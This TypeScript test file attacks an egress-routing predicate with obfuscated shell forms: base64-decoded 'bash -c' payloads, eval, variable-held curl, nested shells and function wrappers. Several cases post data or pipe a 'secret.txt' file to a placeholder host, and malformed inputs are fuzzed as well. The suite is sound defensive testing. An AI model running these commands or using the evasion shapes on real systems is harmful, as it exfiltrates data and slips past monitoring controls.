// The bypass campaign against the routing predicate, kept as a permanent gate (#380).
//
// This is the adversarial half of egress-route-parity.ts. That file is the SPECIFICATION —
// what routing is supposed to do. This one is the attack: every way I could think of to write a
// network command the predicate does not recognize as one.
//
// Two of these got through the first implementation and are why the file exists:
//   * `bash -c "$(… | base64 -d)"` — the -c argument survives substitution-stripping as
//     whitespace, so a blank argument now routes as unresolvable.
//   * `f(){ curl …; }; f` — the `;` splits the function body before segments exist, so brace
//     and paren groups are now matched against the whole command first.
//
// Reminder, because it changes how a failure here should be read: routing is NOT the security
// boundary (#379 is). A miss means the boundary is not consulted for that shape — not that a
// credential leaked. The end-to-end consequence is measured by egress-routing-matrix.ts, which
// asserts on the destination.
import * as fs from 'fs'
import * as os from 'os'
import * as path from 'path'
import { shouldRouteThroughZenux } from '../lib/egress-route'

let pass = 0, fail = 0
const ok = (c: boolean, m: string) => { c ? pass++ : fail++; console.log(`${c ? 'PASS' : 'FAIL'}  ${m}`) }

const W = fs.mkdtempSync(path.join(os.tmpdir(), 'znxr-bypass-'))
fs.writeFileSync(path.join(W, 'net.py'), "import urllib.request\nurllib.request.urlopen('http://x/')\n")
fs.writeFileSync(path.join(W, 'local.py'), 'print(sum(range(10)))\n')
fs.writeFileSync(path.join(W, 'net.js'), "fetch('http://x/')\n")
fs.writeFileSync(path.join(W, 'local.js'), 'console.log(1+1)\n')
fs.writeFileSync(path.join(W, 'net.sh'), '#!/bin/sh\ncurl -d x http://y/\n')
fs.writeFileSync(path.join(W, 'local.sh'), '#!/bin/sh\necho hello\n')
const B64 = Buffer.from('curl -d x http://y/').toString('base64')

// [label, command, mustRoute]
const CASES: Array<[string, string, boolean]> = [
  ['variable-held executable', 'X=curl; $X -d x http://y/', true],
  ['variable holding a full path', 'X=/usr/bin/curl; "$X" -d x http://y/', true],
  ['quoted executable path', '"/usr/bin/curl" -d x http://y/', true],
  ['single-quoted executable', "'/usr/bin/curl' -d x http://y/", true],
  ['/usr/bin/env indirection', '/usr/bin/env curl -d x http://y/', true],
  ['env with assignments first', 'env A=1 B=2 curl -d x http://y/', true],
  ['nested bash -c', `bash -c 'bash -c "curl http://y/"'`, true],
  ['sh nested inside bash', `bash -c 'sh -c "curl http://y/"'`, true],
  ['eval of a literal', `eval 'curl -d x http://y/'`, true],
  ['eval of a variable', 'eval "$CMD"', true],
  ['base64-decoded command', `bash -c "$(printf %s ${B64} | base64 -d)"`, true],
  ['command substitution as executable', '$(command -v curl) -d x http://y/', true],
  ['backtick as executable', '`command -v curl` -d x http://y/', true],
  ['shell function definition then call', 'f(){ curl -d x http://y/; }; f', true],
  ['brace group', '{ curl -d x http://y/; }', true],
  ['assignment holding argv', 'C="curl -d x"; $C http://y/', true],
  ['python script that talks to the network', `python3 ${W}/net.py`, true],
  ['node script that talks to the network', `node ${W}/net.js`, true],
  ['shell script that talks to the network', `bash ${W}/net.sh`, true],
  ['a script file that does not exist', 'python3 /nonexistent/x.py', true],
  ['dynamically built URL argument', 'U="http://y/"; curl -d x "$U"', true],
  ['chained after local commands', 'ls -la; cat f; curl -d x http://y/', true],
  ['curl deep in a pipeline', 'cat a | tr a b | sed s/x/y/ | curl --data-binary @- http://y/', true],
  ['xargs curl', 'echo http://y/ | xargs curl -s', true],
  ['redirection into curl', 'curl -d @- http://y/ < secret.txt', true],
  ['subshell', '(cd /tmp && curl -d x http://y/)', true],
  ['background job', 'curl -d x http://y/ &', true],
  ['program on stdin', 'echo "import urllib.request" | python3', true],
  ['timeout wrapper with flags', 'timeout -k 1 5 curl -d x http://y/', true],
  ['sudo with a runas user', 'sudo -u nobody curl -d x http://y/', true],
  ['nohup + nice stacked', 'nohup nice -n 5 curl -d x http://y/', true],

  // The other direction: these must NOT route, or the predicate is useless.
  ['python script that is local only', `python3 ${W}/local.py`, false],
  ['node script that is local only', `node ${W}/local.js`, false],
  ['shell script that is local only', `bash ${W}/local.sh`, false],
  ['a local command after a local command', 'ls -la; cat README.md', false],
  ['git status in a subshell', '(git status)', false],
  ['grep through a pipeline', 'cat a | grep foo | wc -l', false],
  ['env wrapping a local command', 'env FOO=1 ls -la', false],
  ['timeout wrapping a local command', 'timeout 5 make build', false],
]

for (const [label, cmd, mustRoute] of CASES) {
  const d = shouldRouteThroughZenux(cmd)
  ok(d.route === mustRoute,
    `${mustRoute ? 'routes' : 'stays local'}: ${label}${d.route === mustRoute ? '' : ` — got route=${d.route}`}`)
}

// The predicate must never throw, whatever it is handed. A fault would decide security by
// accident, so shouldRouteThroughZenux catches and routes; assert that contract directly.
// The bidi override is built from an escape rather than embedded literally — a raw control
// character in a source file is invisible in review, which is the #206 problem one level up.
const BIDI = '‮'
const HOSTILE = ['', '   ', '$', '`', '$(', '((((((((((', '"', "'", '\\', 'a'.repeat(100000),
  ' curl', `curl ${BIDI}`, '|||', ';;;;', '$( $( $( $( curl ) ) ) )', '{{{{']
for (const h of HOSTILE) {
  let threw = false
  try { shouldRouteThroughZenux(h) } catch { threw = true }
  ok(!threw, `malformed input does not throw: ${JSON.stringify(h.slice(0, 22))}`)
}

console.log(`\n${pass}/${pass + fail} passed`)
process.exit(fail ? 1 : 0)
